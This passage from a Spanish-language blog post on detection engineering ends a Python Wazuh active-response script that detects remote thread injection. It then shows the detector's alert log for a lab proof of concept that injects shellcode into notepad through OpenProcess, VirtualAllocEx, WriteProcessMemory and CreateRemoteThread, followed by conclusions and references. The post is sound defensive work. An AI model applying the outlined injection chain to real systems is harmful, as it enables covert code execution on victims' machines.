                child_processes = child_processes_dict.get(guid, None)
                is_new = save_detection_json(guid, chain, agent_info, child_processes)
                if not is_new:
                    continue

                summary = generate_alert_summary(guid, chain, child_processes)
                for line in summary.strip().split('\n'):
                    if line.strip():
                        log_message(line)


    finally:
        release_lock(lock_fd)

    sys.exit(0)


if __name__ == "__main__":
    main()
```

Volvemos a ejecutar el POC 2 y boom ....

```bash
 sudo tail -f /var/ossec/logs/active-responses.log | grep --color=always -A 50 "RTI_DETECTOR"

2025-12-13 15:28:45 - RTI_DETECTOR: ALERTA: 1 cadena(s) RTI detectada(s)
2025-12-13 15:28:47 - RTI_DETECTOR: ================================================================================
2025-12-13 15:28:47 - RTI_DETECTOR: RTI CHAIN DETECTED - CRITICAL ALERT
2025-12-13 15:28:47 - RTI_DETECTOR: ================================================================================
2025-12-13 15:28:47 - RTI_DETECTOR: Agent: RTISandbox (10.0.2.15)
2025-12-13 15:28:47 - RTI_DETECTOR: Process GUID: {88dd07be-85e7-693d-ae0d-000000000c00}
2025-12-13 15:28:47 - RTI_DETECTOR: Process Tree:
2025-12-13 15:28:47 - RTI_DETECTOR: C:\\Windows\\System32\\cmd.exe (PID: 7360)
2025-12-13 15:28:47 - RTI_DETECTOR:   └─ \"C:\\Windows\\System32\\cmd.exe\"
2025-12-13 15:28:47 - RTI_DETECTOR:      │
2025-12-13 15:28:47 - RTI_DETECTOR:      ├─> C:\\Users\\mod\\Desktop\\RTI\\poc2\\main.exe (PID: 2476) [MALICIOUS]
2025-12-13 15:28:47 - RTI_DETECTOR:      │   └─ main.exe
2025-12-13 15:28:47 - RTI_DETECTOR:      │      │
2025-12-13 15:28:47 - RTI_DETECTOR:      │      ├─> OpenProcess(0X102A)
2025-12-13 15:28:47 - RTI_DETECTOR:      │      │   └─> Target: C:\\Windows\\system32\\notepad.exe (PID: 8424) [VICTIM]
2025-12-13 15:28:47 - RTI_DETECTOR:      │      │
2025-12-13 15:28:47 - RTI_DETECTOR:      │      ├─> VirtualAllocEx() → RWX Memory
2025-12-13 15:28:47 - RTI_DETECTOR:      │      │   └─> Address: 0x000001EFB0EF0000
2025-12-13 15:28:47 - RTI_DETECTOR:      │      │
2025-12-13 15:28:47 - RTI_DETECTOR:      │      ├─> WriteProcessMemory()
2025-12-13 15:28:47 - RTI_DETECTOR:      │      │
2025-12-13 15:28:47 - RTI_DETECTOR:      │      └─> CreateRemoteThread()
2025-12-13 15:28:47 - RTI_DETECTOR:      │          └─> Thread ID: 5552
2025-12-13 15:28:47 - RTI_DETECTOR:      │              └─> Code executed in: C:\\Windows\\system32\\notepad.exe (PID: 8424)
2025-12-13 15:28:47 - RTI_DETECTOR:      │              │
2025-12-13 15:28:47 - RTI_DETECTOR:      │              └─> Child Process Created: C:\\Windows\\System32\\calc.exe (PID: 4332) [SHELLCODE EXECUTED]
2025-12-13 15:28:47 - RTI_DETECTOR:      │                  └─ calc.exe
2025-12-13 15:28:47 - RTI_DETECTOR: Timeline (11.00 ms):
2025-12-13 15:28:47 - RTI_DETECTOR:   1. Process Created: C:\\Users\\mod\\Desktop\\RTI\\poc2\\main.exe
2025-12-13 15:28:47 - RTI_DETECTOR:      PID: 2476
2025-12-13 15:28:47 - RTI_DETECTOR:      User: DESKTOP-U3L0927\\mod
2025-12-13 15:28:47 - RTI_DETECTOR:      Command: main.exe
2025-12-13 15:28:47 - RTI_DETECTOR:      Parent: C:\\Windows\\System32\\cmd.exe (PID: 7360)
2025-12-13 15:28:47 - RTI_DETECTOR:   2. Dangerous Access: 0X102A
2025-12-13 15:28:47 - RTI_DETECTOR:      Target: C:\\Windows\\system32\\notepad.exe (PID 8424)
2025-12-13 15:28:47 - RTI_DETECTOR:   3. Thread Injected: Thread ID 5552
2025-12-13 15:28:47 - RTI_DETECTOR:      Start Address: 0x000001EFB0EF0000
2025-12-13 15:28:47 - RTI_DETECTOR:   CHILD PROCESSES CREATED BY INJECTED CODE (1):
2025-12-13 15:28:47 - RTI_DETECTOR:      1. C:\\Windows\\System32\\calc.exe (PID: 4332)
2025-12-13 15:28:47 - RTI_DETECTOR:         Command: calc.exe
2025-12-13 15:28:47 - RTI_DETECTOR:         User: DESKTOP-U3L0927\\mod
2025-12-13 15:28:47 - RTI_DETECTOR:         SHA256: 58189CBD4E6DC0C7D8E66B6A6F75652FC9F4AFC7CE0EBA7D67D8C3FEB0D5381F
2025-12-13 15:28:47 - RTI_DETECTOR:   4. Attacker Process Status: C:\\Users\\mod\\Desktop\\RTI\\poc2\\main.exe (PID: 2476) still running
2025-12-13 15:28:47 - RTI_DETECTOR: Hash SHA256: D9FC2BFF94B64B1DB697FD857CE321A0771D41BCC74F1D8A0A3F3BA7E457E68F
2025-12-13 15:28:47 - RTI_DETECTOR: MITRE ATT&CK: T1055 (Process Injection)
2025-12-13 15:28:47 - RTI_DETECTOR: Severity: CRITICAL
2025-12-13 15:28:47 - RTI_DETECTOR: ================================================================================
```

![poc2wazuh.png](T1055/RTI-RWX-Win32/images/poc2wazuh.png)

Conclusiones:

Como mencionamos al inicio, esta variante clásica es la más básica y "fácil" de detectar, entre muchas comillas, porque como vimos, incluso esta variante "simple" requirió un script de AR bastante complejo y más de un dolor de cabeza con configuraciones de Wazuh y Filebeat, pero al menos tenemos telemetría clara de Sysmon que nos permite correlacionar la cadena completa del ataque.

Hemos recorrido desde entender cómo Sysmon registra cada paso de la inyección hasta construir un "sistema" de detección con AR. Los dos POCs nos han permitido ver la diferencia entre una detección básica y una que captura el comportamiento completo del ataque, incluyendo procesos hijos que aparecen como si fueran creados por el proceso víctima.

Esta base que hemos establecido aquí será importante para más adelante abordar otras variantes como Process Hollowing, Thread Hijacking o APC Injection. Variantes que, como ya adelantamos, no pueden detectarse tan fácilmente con telemetría tradicional y requieren técnicas de detección más sofisticadas. Y probablemente, más dolores de cabeza.

Pero eso es tema para otra parte.

Salu2!!

Refs:

https://www.picussecurity.com/red-report
https://hackers-arise.com/malware-analysis-process-injection-in-the-remcos-rat/
https://www.elastic.co/security-labs/dissecting-remcos-rat-part-one
https://www.elastic.co/blog/ten-process-injection-techniques-technical-survey-common-and-trending-process
https://attack.mitre.org/software/S0058/
https://attack.mitre.org/software/S0324/
http://attack.mitre.org/software/S0390/
https://attack.mitre.org/software/S1030/
https://attack.mitre.org/techniques/T1055/001/